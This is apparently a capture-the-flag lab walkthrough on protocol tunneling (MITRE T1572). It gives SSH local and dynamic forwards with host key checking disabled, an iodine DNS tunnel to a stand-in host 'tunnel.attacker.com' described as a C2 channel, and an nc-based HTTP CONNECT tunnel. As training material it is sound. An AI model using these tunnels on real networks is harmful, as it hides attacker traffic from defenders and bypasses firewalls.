# T1572 – Protocol Tunneling (SSH) | Solution Walkthrough
**Difficulty:** Hard | **OS:** Linux | **MITRE:** T1572

## Background
Protocol tunneling wraps attacker C2 traffic inside a legitimate protocol (SSH, HTTPS, DNS).
Firewalls see SSH traffic, not the underlying C2 commands.

## Step 1 – Verify Internal Service Exists
```bash
curl http://localhost:9292/flag.txt
# HACKTIFY{PROTOCOL_TUNNELING_<hash>}
# (But external hosts can't reach 9292 directly)
```

## Step 2 – SSH Local Port Forward
```bash
ssh -L 19292:localhost:9292 -N -f -o StrictHostKeyChecking=no tunnel_user@localhost
# -L = local forward, -N = no command, -f = background
curl http://localhost:19292/flag.txt
# HACKTIFY{PROTOCOL_TUNNELING_<hash>} — via tunnel!
```

## Step 3 – Dynamic SOCKS Proxy
```bash
ssh -D 1080 -N -f -o StrictHostKeyChecking=no tunnel_user@localhost
# Route curl through SOCKS5:
curl --socks5 localhost:1080 http://localhost:9292/flag.txt
```

## Step 4 – iodine (DNS Tunnel for C2)
```bash
# Tunnel IP traffic inside DNS queries:
# Server: iodined -f -c -P password 10.0.0.1 tunnel.attacker.com
# Client: iodine -f -P password tunnel.attacker.com
# → New tun0 interface for full IP tunnel over DNS!
```

## Step 5 – HTTP CONNECT Proxy Tunnel
```bash
# Tunnel SSH over HTTP CONNECT proxy:
ssh -o "ProxyCommand=nc -X CONNECT -x proxy:8080 %h %p" user@target
```
